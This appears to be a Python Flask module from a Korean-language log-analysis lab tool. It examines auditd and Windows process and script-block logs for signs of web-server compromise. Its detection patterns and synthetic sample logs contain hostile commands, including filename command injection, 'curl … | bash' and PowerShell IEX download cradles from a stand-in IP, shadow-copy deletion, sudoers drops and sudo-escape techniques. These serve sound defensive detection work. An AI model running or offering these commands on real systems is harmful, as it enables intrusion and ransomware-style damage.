"""실행한 프로그램의 기록 살펴보기: 리눅스 auditd와 윈도우 이벤트(4688, 4104)에서 웹 서버가 띄운 셸과 그 뒤에 한 일을 찾는다.

명령줄에는 비밀번호가 그대로 남으므로, 화면에 보이는 명령은 모두 가린 다음에 보여 준다. 적힌 명령은 실행하지 않는다.
"""

import csv
import io
import ipaddress
import re
from collections import Counter, defaultdict
from dataclasses import dataclass, field
from datetime import datetime, timezone

from flask import Response, render_template, request

from lab.command_tool import covered, look_command
from lab.log_check import MAX_LINES, MAX_LOG, line_list, unpack
from lab.login_log import Reader
from lab.pcap_base import Findings, clean

RECORD = re.compile(r"(?:node=\S{1,255} )?type=(?P<type>[A-Z_0-9]{2,40}) msg=audit\((?P<ts>\d{9,11})\.(?P<ms>\d{1,3}):(?P<serial>\d{1,12})\): ?(?P<rest>.*)", re.S)
PAIR = re.compile(r"(?<![\w\[])(\w{1,24}(?:\[\d{1,5}\])?)=(\"[^\"]*\"|'[^']*'|[^\s'\x1d]*)")
HEX = re.compile(r"(?:[0-9A-F]{2}){1,20000}")
# 윈도우: 이벤트의 글은 언어마다 달라서, 이름이 정해진 칸만 뽑는다
COMMAND = """\
$ids = @{LogName='Security'; Id=4688,1102}, @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104}
$ids | ForEach-Object { Get-WinEvent -MaxEvents 20000 -FilterHashtable $_ -ErrorAction SilentlyContinue } | ForEach-Object {
  $e = $_; $x = [xml]$e.ToXml(); $d = @{}
  foreach ($v in $x.Event.EventData.Data) { if ($v.Name) { $d[$v.Name] = $v.'#text' } }
  $by = if ($e.Id -eq 1102) { $x.Event.UserData.LogFileCleared.SubjectUserName } else { $d['SubjectUserName'] }
  [pscustomobject]@{ Time = $e.TimeCreated.ToString('o'); Id = $e.Id; User = $by; Parent = $d['ParentProcessName']
    Program = $d['NewProcessName']; Line = $d['CommandLine']; Script = $d['ScriptBlockText']; Block = $d['ScriptBlockId']; Part = $d['MessageNumber'] }
} | Export-Csv (Join-Path ([Environment]::GetFolderPath('Desktop')) run.csv) -NoTypeInformation -Encoding UTF8
"""
COLUMNS = ["Time", "Id", "User", "Parent", "Program", "Line", "Script", "Block", "Part"]
HEAD = re.compile(r'\ufeff?"?Time"?,"?Id"?,"?User"?,"?Parent"?,"?Program"?,')
WEB_USER = re.compile(r"www-data|nginx|apache|httpd|wwwrun|http|tomcat\d{0,2}|uid 33|.*AppPool", re.I)
WEB_PROGRAM = re.compile(r"w3wp|nginx|httpd|apache2?|php-fpm[\d.]{0,5}|php-cgi|tomcat\d{0,2}|sqlservr", re.I)
SHELLS = re.compile(r"(?:ba|da|z|k|a|c|tc)?sh|cmd|powershell|pwsh", re.I)
OFFICE = re.compile(r"winword|excel|powerpnt|outlook|msaccess|onenote|hwp|acrord32|acrobat", re.I)
RUNNERS = re.compile(r"cmd|powershell|pwsh|mshta|[wc]script|rundll32|regsvr32|certutil|bitsadmin", re.I)
FETCHERS = {"curl", "wget"}
LOOKING = re.compile(  # 들어온 사람이 가장 먼저 둘러보는 명령
    r"^(?:\S{0,80}[/\\])?(?:(?P<a>id|whoami|uname|hostname|ifconfig|ipconfig|systeminfo|ps|w|netstat|ss|arp|tasklist|quser)(?:\.exe)?(?:\s|$)|(?P<b>cat|type|head|less)\s.{0,60}(?:/etc/(?:passwd|shadow|os-release|issue|crontab)|\.env\b)"
    r"|(?P<c>ip)\s{1,3}(?:a|r|addr|route)|(?P<d>sudo)\s{1,3}-l|(?P<e>find)\s.{0,100}-perm|(?P<f>net1?(?:\.exe)?)\s{1,3}(?:user|localgroup|group|view)|(?P<g>nltest|dsquery|getcap)\b)", re.I)
ACCOUNTS = re.compile(r"/etc/(?:passwd|shadow|group|gshadow|sudoers(?:\.d/\S{0,100})?)|\S{0,200}/\.ssh/authorized_keys|/etc/ssh/sshd_config")
KEEPERS = {"passwd", "chpasswd", "useradd", "usermod", "userdel", "groupadd", "groupmod", "groupdel", "gpasswd", "adduser", "deluser", "visudo", "vipw", "chage", "chfn", "chsh", "dpkg", "dpkg-preconfigure", "rpm", "dnf", "yum", "systemd-sysusers",
           "ssh-copy-id", "cloud-init", "unix_chkpwd"}
TEMP = re.compile(r"(?P<shm>/dev/shm/|/run/shm/)|/(?:var/)?tmp/|[a-z]:\\(?:windows\\temp|users\\public|perflogs)\\|\\appdata\\local\\temp\\", re.I)
# 다른 일을 하는 프로그램에 든, 명령을 실행하는 기능. sudo로 허락한 프로그램에서 관리자의 셸을 꺼낼 때 쓴다
BORROWED = re.compile(r"\btar\b.{0,300}--(?:checkpoint-action[= ]exec|to-command|use-compress-program)|\bfind\b.{0,300}\s-(?:exec|ok)(?:dir)?\s{1,3}(?:/\S{0,30}/)?(?:ba|da|z)?sh\s{0,3}(?:-p\s{0,3})?(?=\\?;|\+|[\"']|$)|\b[gmn]?awk\b.{0,200}\bsystem\s{0,3}\(\s{0,3}\\?[\"']?[^\"')\s]{0,30}sh\b|\b(?:vim?|less|man|nano)\b.{0,200}!\s{0,3}\S{0,20}sh\b"
                      r"|\b(?:python[\d.]{0,4}|perl|ruby)\b.{0,200}\b(?:os\.system|pty\.spawn|os\.exec\w{1,3}|exec)\b.{0,60}\bsh\b|\bzip\b.{0,200}\s-TT\b", re.I)
MAX_COMMANDS, FOLLOW, SOON = 3000, 1800, 2
SAFE_ADVICE = "그 서버를 네트워크에서 떼고, 메모리와 디스크를 남긴 다음 조사합니다. 셸을 얻은 사람은 무엇이든 바꿨을 수 있으니 서버를 새로 만드는 것이 안전합니다. "


@dataclass
class Event:
    no: int
    ts: float
    at: str
    kind: str  # run, script, file, user, stopped, cleared, login
    who: str
    program: str = ""  # 이름만
    path: str = ""
    line: str = ""  # 가리지 않은 명령. 화면에 옮길 때는 say()로 가린다
    parent: str = ""
    ip: str = ""
    group: str = ""  # 같은 셸이나 같은 세션에서 한 일을 묶는 값
    failed: bool = False
    pid: str = ""


@dataclass
class Looked:
    name: str
    place: str
    period: str
    findings: list
    counts: list
    after: list  # (시각, 누가, 명령)
    people: list
    events: list = field(default_factory=list, repr=False)
    skipped: int = 0
    truncated: bool = False
    notes: list = field(default_factory=list)
    dated: bool = True


def base(path):
    name = path.replace("\\", "/").rpartition("/")[2]
    return name[:-4] if name.lower().endswith(".exe") else name


def say(line, size=300):
    """화면에 보여도 되는 명령."""
    return clean(covered(line[:5000]), size)


def stamp(ts):
    return datetime.fromtimestamp(ts, timezone.utc).strftime("%Y-%m-%d %H:%M:%S")


# ---- 리눅스 auditd ----

def value(text):
    """auditd는 빈칸이나 한글이 든 값을 따옴표 대신 16진수로 적는다."""
    if text[:1] in "\"'":
        return text[1:-1]
    if len(text) >= 4 and HEX.fullmatch(text):
        return bytes.fromhex(text).replace(b"\0", b" ").decode("utf-8", "replace")
    return "" if text in ("(null)", "(none)", "?") else text


def pairs(rest):
    plain, _, named = rest.partition("\x1d")
    if not named and (m := re.search(r"(?:\"|\)|'|\d)(ARCH=|AUID=\"|UID=\"|SADDR=|OUID=\")", plain)):
        plain, named = plain[:m.start(1)], plain[m.start(1):]  # 복사하면서 구분하는 글자가 사라진 것
    said = {}
    if m := re.search(r" ?msg='(.*)'", plain, re.S):  # 로그인처럼 프로그램이 적은 것은 한 겹 안에 있다
        plain, said = plain[:m.start()], {k: value(v) for k, v in PAIR.findall(m[1])}
    return {k: v for k, v in PAIR.findall(plain)}, said, {k: value(v) for k, v in PAIR.findall(named)}


class Audit:
    def __init__(self):
        self.groups, self.skipped, self.names, self.places, self.events = {}, 0, {}, {}, []

    def row(self, no, row):
        m = RECORD.fullmatch(row)
        if not m:
            self.skipped += 1
            return
        key = m["ts"], m["serial"]
        self.groups.setdefault(key, (no, float(f"{m['ts']}.{m['ms']}"), []))[2].append((m["type"], m["rest"]))

    def finish(self):
        for no, ts, rows in self.groups.values():
            self.group(no, ts, rows)
        self.events.sort(key=lambda e: (e.ts, e.no))

    def group(self, no, ts, rows):
        call, names, args, files = {}, {}, {}, []
        for kind, rest in rows:
            plain, said, named = pairs(rest)
            if kind == "SYSCALL":
                call, names = plain, named
            elif kind == "EXECVE":
                args.update(plain)
            elif kind == "PATH":
                files.append((value(plain.get("name", "")), plain.get("nametype", "")))
            else:
                self.said(no, ts, kind, plain, said, named)
        if not call:
            return
        pid, ppid, ses = call.get("pid", ""), call.get("ppid", ""), call.get("ses", "")
        who = self.who(call, names)
        e = Event(no, ts, stamp(ts), "", who, value(call.get("comm", "")), value(call.get("exe", "")), parent=self.names.get(ppid, ""), group=ppid, ip=self.places.get(ses, ""), failed=call.get("success") == "no", pid=pid)
        if args:
            words = words_of(args)
            e.kind, e.program, e.line = "run", base(words[0]) if words else e.program, line_of(words)
            self.names[pid] = e.program
            self.events.append(e)
        elif hit := next((path for path, kind in files if kind != "PARENT" and ACCOUNTS.fullmatch(path)), ""):
            e.kind, e.line = "file", hit
            self.events.append(e)

    @staticmethod
    def who(call, names):
        """로그인한 사람. 로그인을 거치지 않은 프로그램이면 그 프로그램의 계정."""
        for field_name in ("auid", "uid"):
            number = call.get(field_name, "")
            if number not in ("", "4294967295", "-1", "unset"):
                name = names.get(field_name.upper(), "")
                return clean(name if name and not name.startswith("unknown(") else {"0": "root"}.get(number, f"uid {number}"), 64)
        return "알 수 없음"

    def said(self, no, ts, kind, plain, said, named):
        who = clean(named.get("AUID", "").replace("unset", "") or named.get("UID", "") or {"0": "root"}.get(plain.get("uid", ""), "") or "알 수 없음", 64)
        if kind in ("USER_LOGIN", "USER_START", "CRED_ACQ") and said.get("addr") and said.get("res", "success") == "success":
            try:
                self.places[plain.get("ses", "")] = str(ipaddress.ip_address(said["addr"]))
            except ValueError:
                pass
        elif kind in ("ADD_USER", "DEL_USER") and said.get("res") == "success":
            name = named.get("ID", "")
            account = said.get("acct") or (name if name and not name.startswith("unknown(") else f"번호 {said.get('id', '')}")
            self.events.append(Event(no, ts, stamp(ts), "user", who, base(said.get("exe", "")), line=f"{'계정을 만듦' if kind == 'ADD_USER' else '계정을 지움'}: {clean(account, 64)}", ip=self.places.get(plain.get("ses", ""), "")))
        elif kind == "DAEMON_END" or kind == "CONFIG_CHANGE" and (plain.get("op") == "remove_rule" or plain.get("audit_enabled") == "0"):
            self.events.append(Event(no, ts, stamp(ts), "stopped", who, line="기록하는 프로그램을 멈춤" if kind == "DAEMON_END" else "기록할 규칙을 지우거나 끔", ip=self.places.get(plain.get("ses", ""), "")))


def words_of(args):
    """a0, a1 … 과, 아주 길어서 a2[0], a2[1] 로 나뉜 것을 이어 붙인다."""
    found = defaultdict(dict)
    for key, text in args.items():
        if m := re.fullmatch(r"a(\d{1,5})(?:\[(\d{1,5})\])?", key):
            found[int(m[1])][int(m[2] or 0)] = text
    out = []
    for n in sorted(found)[:500]:
        parts = [found[n][k] for k in sorted(found[n])]
        out.append(value("".join(parts)) if len(parts) > 1 and all(HEX.fullmatch(p) for p in parts) else "".join(map(value, parts)))
    return out


def line_of(words):
    if len(words) >= 3 and SHELLS.fullmatch(base(words[0])) and re.fullmatch(r"-\w{0,5}c", words[1]):
        return words[2]
    return " ".join(f'"{w}"' if re.search(r"\s", w) else w for w in words)


# ---- 윈도우 ----

def read_windows(text):
    events, skipped, blocks = [], 0, {}
    csv.field_size_limit(max(csv.field_size_limit(), MAX_LOG))
    try:
        for no, row in enumerate(csv.DictReader(io.StringIO(text.lstrip("\ufeff").replace("\0", ""))), 2):
            if no > MAX_LINES:
                break
            cell = {key: (row.get(key) or "").strip()[:100_000] for key in COLUMNS}
            try:
                if not re.match(r"\d{4}-\d\d-\d\dT", cell["Time"]) or cell["Id"] not in ("4688", "4104", "1102"):
                    raise ValueError
                ts = Reader().time(cell["Time"])
            except ValueError:
                skipped += 1
                continue
            e = Event(no, ts, stamp(ts), "run", clean(cell["User"], 64) or "알 수 없음", base(cell["Program"]), cell["Program"], cell["Line"] or cell["Program"], base(cell["Parent"]))
            if cell["Id"] == "1102":
                e.kind, e.line = "cleared", "보안 기록을 지움"
            elif cell["Id"] == "4104":
                e.kind, e.program, e.line = "script", "powershell", cell["Script"]
                e.who = clean(cell["User"], 64) or "PowerShell"
                part = int(cell["Part"]) if re.fullmatch(r"\d{1,4}", cell["Part"], re.A) else 1
                if cell["Block"]:  # 긴 스크립트는 여러 이벤트로 나뉜다
                    blocks.setdefault(cell["Block"], []).append((part, e))
                    continue
            events.append(e)
    except csv.Error as exc:
        raise ValueError("CSV로 읽지 못했습니다. 만들어진 파일을 고치지 말고 그대로 올려 주세요.") from exc
    for parts in blocks.values():
        parts.sort(key=lambda p: p[0])
        first = parts[0][1]
        first.line = "".join(e.line for _n, e in parts)[:200_000]
        events.append(first)
    return sorted(events, key=lambda e: (e.ts, -e.no)), skipped  # 윈도우는 최근 것부터 적는다


# ---- 찾기 ----

def is_web(e):
    return bool(WEB_USER.fullmatch(e.who) or WEB_PROGRAM.fullmatch(e.parent))


def add(out, key, e, level, title, why, fix, proof="", where=""):
    return out.add(key, e.no, f"{e.at} {proof or say(e.line)}", severity=level, title=title, where=where or f"계정 {e.who}" + (f", {e.parent}이(가) 띄움" if e.parent else ""), why=why, fix=fix, filter="", deep="", actor=e.ip)


def find_web(events, out):
    """웹 서버의 계정으로 한 일. 웹 서버는 셸을 띄울 일이 거의 없다."""
    mine = [e for e in events if e.kind in ("run", "script") and is_web(e)]
    shells = [e for e in mine if SHELLS.fullmatch(e.program)]
    looks = {}
    for e in mine:
        for row in re.split(r"[;|&\n]+", e.line[:5000]):
            if m := LOOKING.search(row.strip()):
                looks.setdefault(next(filter(None, m.groups())).lower(), e)
    if len(looks) >= 2:
        for e in looks.values():
            add(out, ("tour",), e, "높음", "웹 서버의 계정으로 서버를 둘러봄", f"웹 프로그램이 스스로 할 까닭이 없는 명령 {len(looks)}가지입니다. 구멍으로 들어온 사람은 자기가 누구이고 어디에 있는지부터 확인합니다.",
                SAFE_ADVICE + "같은 시각의 웹 접속 기록에서 어떤 요청이 이 명령을 실행시켰는지 찾습니다.", where=f"계정 {e.who}")
    for e in shells:
        add(out, ("webshell", e.who), e, "중간", "웹 서버가 셸을 띄움", "그림을 줄이거나 메일을 보내려고 원래 이렇게 하는 프로그램도 있습니다. 날마다 같은 명령이면 그런 것이고, 처음 보는 명령이면 명령어 주입이나 올린 파일로 들어온 것입니다.",
            "명령이 우리 코드에 있는 것인지 찾아봅니다. 있다면 셸을 거치지 않게(`shell=False`, 인자 목록) 고칩니다. 없다면 침입으로 보고 다룹니다.", where=f"계정 {e.who}")


def find_office(events, out):
    for e in events:
        if e.kind == "run" and OFFICE.fullmatch(e.parent) and RUNNERS.fullmatch(e.program):
            add(out, ("office", e.who, e.parent.lower()), e, "높음", "문서 프로그램이 명령을 실행함", f"`{clean(e.parent, 40)}`이(가) `{clean(e.program, 40)}`을(를) 띄웠습니다. 문서에 든 매크로나 취약점으로 악성코드를 받을 때의 모양입니다.", "그 컴퓨터를 네트워크에서 떼고, 그때 연 문서와 그 문서를 보낸 메일을 찾습니다. 같은 메일을 받은 사람도 확인합니다.")


def find_commands(events, out):
    """명령 풀기 도구의 판정을 그대로 쓴다. 똑같은 명령은 한 번만 본다."""
    known, left = {}, 0
    for e in events:
        if e.kind not in ("run", "script") or len(e.line) < 4:
            continue
        if e.line not in known:
            if len(known) >= MAX_COMMANDS:
                left += 1
                continue
            looked = look_command(e.line)
            known[e.line] = [i for i in looked.issues if i.severity in ("높음", "중간")] if looked else []
        for i in known[e.line]:
            add(out, ("command", i.title, e.who), e, i.severity, i.title, i.why, "누가 왜 실행했는지 확인합니다. 모르는 일이면 그 컴퓨터를 네트워크에서 떼고, 이 명령의 앞뒤에 한 일을 봅니다.")
    return left


def find_pipes(events, out):
    """`curl … | sh`는 두 프로그램으로 따로 적힌다. 같은 셸이 거의 동시에 띄웠는지 본다."""
    recent = {}
    for e in events:
        if e.kind != "run" or not e.group:
            continue
        if e.program in FETCHERS and not re.search(r"\s(?:-o|-O|--output\S*|--remote-name)\b", e.line):
            recent[e.group] = e
        elif SHELLS.fullmatch(e.program) and " " not in e.line.strip() and (got := recent.get(e.group)) and e.ts - got.ts <= SOON:
            add(out, ("command", "인터넷에서 받아 바로 실행함", e.who), got, "중간", "인터넷에서 받아 바로 실행함", "받은 글을 눈으로 볼 틈 없이 셸에 넘겼습니다. 무엇이 실행됐는지는 이 줄에 없고, 그 뒤의 명령에 나옵니다.", "그 주소를 다시 열어 보지 말고, 바로 뒤에 실행된 명령을 봅니다.", f"{say(got.line)} | {e.program}")


def find_borrowed(events, out):
    for e in events:
        if e.kind == "run" and BORROWED.search(e.line[:3000]):
            sudo = e.program == "sudo" or e.who == "root"
            add(out, ("borrowed", e.who), e, "높음" if sudo else "중간", "다른 프로그램에 든 기능으로 셸을 엶", "묶거나 찾는 프로그램에도 중간에 다른 명령을 실행하는 기능이 있습니다. " + ("관리자 권한으로 이렇게 했으므로 이 뒤의 일은 모두 관리자가 한 일입니다." if sudo else "제한된 권한에서 빠져나올 때 자주 씁니다."),
                "`sudo`로 허락한 프로그램의 목록에서 이 프로그램을 빼거나, 인자까지 정해 둔 스크립트로 바꿉니다. 서버 권한 살펴보기에 `sudo -l`의 결과를 넣으면 다른 것도 찾아 줍니다.")


def find_changes(events, out):
    for e in events:
        if e.kind == "file" and not e.failed:
            by_hand = e.program not in KEEPERS
            add(out, ("file", e.line, by_hand), e, "높음" if by_hand else "낮음", "계정이나 권한 파일을 직접 고침" if by_hand else "계정이나 권한 파일이 바뀜",
                "계정을 다루는 프로그램이 아니라 다른 프로그램으로 이 파일을 고쳤습니다. 비밀번호 없는 관리자나 남의 열쇠를 넣을 때 이렇게 합니다. 편집기로 직접 고쳤을 수도 있습니다." if by_hand else "계정을 다루는 프로그램이 고쳤습니다. 누가 시킨 일인지만 확인하면 됩니다.",
                "파일의 지금 내용에서 모르는 줄을 찾습니다. 어제의 사본이 있으면 달라진 것 살펴보기에 넣어 견줍니다.", f"{clean(e.line, 120)} ← {clean(e.program, 40)}", where=clean(e.line, 120))
        elif e.kind == "user":
            add(out, ("user", e.line), e, "중간", "계정을 만들거나 지움", "들어온 사람이 다시 들어올 길로 계정을 만들기도 합니다.", "담당자가 한 일인지 확인합니다.")
        elif e.kind in ("stopped", "cleared"):
            wiped = e.kind == "cleared"
            add(out, (e.kind, e.who), e, "높음" if wiped else "중간", "윈도우의 보안 기록을 지움" if wiped else "실행 기록을 멈추거나 규칙을 지움", "이 뒤에 한 일은 남지 않았거나, 앞서 한 일이 사라졌습니다. " + ("보안 기록은 저절로 지워지지 않으므로 사람이 한 일입니다." if wiped else "컴퓨터를 끌 때도 남는 줄이라, 다시 켜진 기록이 이어지는지 봅니다."),
                "다른 곳에 보내 둔 기록이 있으면 그쪽을 봅니다. 앞으로는 기록이 남는 즉시 다른 컴퓨터로 보냅니다.")


def find_places(events, out):
    for e in events:
        if e.kind == "run" and (m := TEMP.search(e.line.split(" ", 1)[0].strip('"') if not e.path.startswith("/") else e.line.split(" ", 1)[0]) or TEMP.match(e.path)):
            hidden = bool(m["shm"])
            add(out, ("temp", e.who, base(e.path or e.line)), e, "높음" if hidden else "중간" if e.path.startswith("/") or "\\public\\" in e.path.lower() else "낮음", "임시 폴더의 프로그램을 실행함", "누구나 쓸 수 있는 폴더라, 침입한 사람이 받은 파일을 놓고 실행하는 곳입니다." + (" 메모리에만 있는 폴더라 껐다 켜면 증거도 사라집니다." if hidden else " 설치 프로그램도 잠깐 이곳을 씁니다."),
                "끄기 전에 그 파일을 다른 곳에 복사하고, 파일 살펴보기에 넣어 봅니다.", where=f"계정 {e.who}")


def look_run(text, name="붙여 넣은 기록"):
    truncated, text = len(text) > MAX_LOG, text[:MAX_LOG].lstrip("\ufeff")
    windows = bool(HEAD.match(text))
    if windows:
        events, skipped = read_windows(text)
    else:
        log = Audit()
        for no, row in enumerate(text.split("\n")[:MAX_LINES], 1):
            if row.strip():
                log.row(no, row.strip("\r\n ")[:60_000])
        log.finish()
        events, skipped = log.events, log.skipped
    if not events:
        raise ValueError("실행한 프로그램의 기록을 찾지 못했습니다. 리눅스는 `/var/log/audit/audit.log`를, 윈도우는 아래 명령으로 만든 CSV를 넣어 주세요. 리눅스라면 `execve`를 적는 규칙이 있어야 남습니다.")
    out = Findings()
    find_web(events, out)
    find_office(events, out)
    left = find_commands(events, out)
    find_pipes(events, out)
    find_borrowed(events, out)
    find_changes(events, out)
    find_places(events, out)
    findings = out.sorted()[:200]
    runs = [e for e in events if e.kind in ("run", "script")]
    busy, kinds = Counter(e.who for e in runs), defaultdict(set)
    for e in runs:
        kinds[e.who].add(e.program)
    looked = Looked(name, "윈도우" if windows else "리눅스", f"{events[0].at} ~ {events[-1].at} (UTC)", findings, [("실행", len(runs)), ("계정", len(busy)), ("그 밖의 일", len(events) - len(runs))],
                    follow(events, findings), [(who, n, len(kinds[who])) for who, n in busy.most_common(15)], events, skipped, truncated)
    if left:
        looked.notes.append(f"서로 다른 명령이 많아 {MAX_COMMANDS:,}가지까지만 자세히 봤습니다. 나머지는 {left:,}번입니다.")
    if windows and runs and not any(" " in e.line.strip('"') for e in runs):
        looked.notes.append("프로그램의 이름만 있고 명령줄이 없습니다. 기록 준비 안내의 설정을 켜야 무엇을 시켰는지 남습니다.")
    if not windows and not any(is_web(e) for e in runs):
        looked.notes.append("웹 서버의 계정으로 실행한 것이 없습니다. 웹 서버는 로그인을 거치지 않아, 로그인한 사람(`auid>=1000`)만 적는 규칙에는 남지 않습니다. `-F uid=33`처럼 웹 서버의 계정을 적은 규칙이 따로 있는지 확인하세요.")
    if findings and not any(f.actor for f in findings):
        looked.notes.append("이 기록에는 어디서 시킨 일인지 적혀 있지 않습니다. 같은 시각의 웹 접속 기록이나 로그인 기록과 견주어야 주소를 알 수 있습니다.")
    return looked


def follow(events, findings):
    """가장 급한 일이 처음 일어난 뒤 30분 동안, 같은 계정과 그 계정이 띄운 프로그램이 한 일."""
    start = {no for f in findings if f.severity == "높음" for no in f.frames}
    first = next((e for e in events if e.no in start), None)
    if not first:
        return []
    rows, family = [], set()
    for e in events:
        if 0 <= e.ts - first.ts <= FOLLOW and (e.who == first.who or e.group and e.group in family - {""} or e.kind == "stopped"):
            family.add(e.pid)
            rows.append((e.at, e.who, say(e.line, 200)))
    return rows[:80]


def is_run_log(text):
    if HEAD.match(text):
        return True
    rows = [row for row in text[:20_000].splitlines() if row.strip()][:20]
    return bool(rows) and sum(bool(re.match(r"(?:node=\S{1,255} )?type=[A-Z_0-9]{2,40} msg=audit\(\d", row)) for row in rows) * 2 >= len(rows)


def as_text(looked):
    lines = [f"실행한 프로그램의 기록 보고서: {looked.name}", f"{looked.place}, {looked.period}", ""]
    for n, f in enumerate(looked.findings, 1):
        lines += [f"{n}. [{f.severity}] {f.title}", f"   위치: {f.where}" + (f", 주소 {f.actor}" if f.actor else ""), f"   기록의 줄: {line_list(f.frames)}", *(f"   {row}" for row in f.evidence), f"   이유: {f.why}", f"   할 일: {f.fix}", ""]
    if not looked.findings:
        lines += ["확인할 것을 찾지 못했습니다. 안전하다는 보증은 아닙니다.", ""]
    if looked.after:
        lines += ["그 뒤에 이어진 일", *(f"   {at} {who}: {line}" for at, who, line in looked.after), ""]
    return "\n".join([*lines, *looked.notes]).replace("`", "")


# ---- 연습용 기록 ----

def audit_rows(ts, serial, who, words, pid, ppid, auid="4294967295", ses="4294967295", exe=""):
    """auditd가 프로그램 하나를 실행할 때 적는 줄들."""
    def write(word):
        return f'"{word}"' if re.fullmatch(r"[!#-~]*", word, re.A) else word.encode().hex().upper()
    uid = {"root": 0, "www-data": 33}.get(who, 1000)
    at, name = f"audit({ts}.120:{serial})", base(words[0])
    login = "unset" if auid == "4294967295" else who
    return [f'type=SYSCALL msg={at}: arch=c000003e syscall=59 success=yes exit=0 items=2 ppid={ppid} pid={pid} auid={auid} uid={uid} gid={uid} euid={uid} tty=(none) ses={ses} comm="{name[:15]}" exe="{exe or "/usr/bin/" + name}" key="run"\x1dARCH=x86_64 SYSCALL=execve AUID="{login}" UID="{who}"',
            f"type=EXECVE msg={at}: argc={len(words)} " + " ".join(f"a{n}={write(word)}" for n, word in enumerate(words))]


def sample_audit_log():
    start, rows, serial = 1799805600, [], 900
    for minute, who, words, pid, ppid in [
            (0, "www-data", ["sh", "-c", "convert /srv/up/81.png -resize 200 /srv/up/81s.png"], 4101, 1200), (22, "www-data", ["sh", "-c", "convert /srv/up/82.png -resize 200 /srv/up/82s.png"], 4180, 1200),
            (41, "www-data", ["sh", "-c", "convert /srv/up/x;id;uname -a -resize 200 /srv/up/xs.png"], 4211, 1200), (41, "www-data", ["id"], 4212, 4211), (43, "www-data", ["sh", "-c", "cat /etc/passwd"], 4230, 1200),
            (46, "www-data", ["sh", "-c", "curl -s http://203.0.113.77/k.sh | bash"], 4244, 1200), (47, "www-data", ["/dev/shm/.k/kworker", "-o", "203.0.113.77:443"], 4260, 4245)]:
        serial += 1
        rows += audit_rows(start + minute * 60, serial, who, words, pid, ppid, exe=words[0] if words[0].startswith("/") else "")
    at = f"audit({start + 52 * 60}.400:{serial + 1})"
    rows += [f'type=SYSCALL msg={at}: arch=c000003e syscall=257 success=yes exit=3 items=2 ppid=4260 pid=4301 auid=4294967295 uid=0 gid=0 euid=0 tty=(none) ses=4294967295 comm="tee" exe="/usr/bin/tee" key="account"\x1dSYSCALL=openat AUID="unset" UID="root"',
             f'type=PATH msg={at}: item=1 name="/etc/sudoers.d/90-backup" inode=991 nametype=CREATE']
    return "\n".join(rows) + "\n"


def windows_rows(rows):
    """COMMAND가 만드는 모양의 CSV. 윈도우처럼 최근 것부터 적는다."""
    box = io.StringIO()
    made = csv.writer(box, quoting=csv.QUOTE_ALL, lineterminator="\n")
    made.writerow(COLUMNS)
    made.writerows([f"{at}.1234567+09:00", *rest] for at, *rest in reversed(rows))
    return box.getvalue()


def sample_windows_log():
    office, shell = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    day = "2027-01-12T"
    return windows_rows([
        (day + "09:01:10", 4688, "mina", r"C:\Windows\explorer.exe", office, f'"{office}" /n "C:\\Users\\mina\\Downloads\\invoice.docm"', "", "", ""),
        (day + "09:01:32", 4688, "mina", office, shell, "powershell.exe -NoP -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.77/a.ps1')\"", "", "", ""),
        (day + "09:01:34", 4104, "", "", "", "", "Add-MpPreference -ExclusionPath C:\\Users\\Public", "7d1c", 1),
        (day + "09:02:05", 4688, "mina", shell, r"C:\Users\Public\svc.exe", r"C:\Users\Public\svc.exe", "", "", ""),
        (day + "09:04:40", 4688, "mina", r"C:\Users\Public\svc.exe", r"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", "", "", ""),
        (day + "09:20:00", 1102, "mina", "", "", "", "", "", "")])


def register(app):
    @app.route("/logs/run", methods=["GET", "POST"])
    def run_log():
        looked = error = None
        if request.method == "POST":
            upload, sample = request.files.get("file"), request.form.get("sample")
            try:
                if sample:
                    looked = look_run(sample_windows_log() if sample == "windows" else sample_audit_log(), "연습용 기록")
                elif upload and upload.filename:
                    looked = look_run(unpack(upload.read()), clean(upload.filename, 100))
                elif request.form.get("text", "").strip():
                    looked = look_run(request.form["text"])
                else:
                    error = "기록 파일을 고르거나 내용을 붙여 넣어 주세요."
            except ValueError as exc:
                error = str(exc)
        if looked and request.form.get("format") == "txt":
            return Response(as_text(looked), content_type="text/plain; charset=utf-8", headers={"Content-Disposition": "attachment; filename=run-report.txt"})
        return render_template("run_log.html", looked=looked, error=error, line_list=line_list, command=COMMAND)
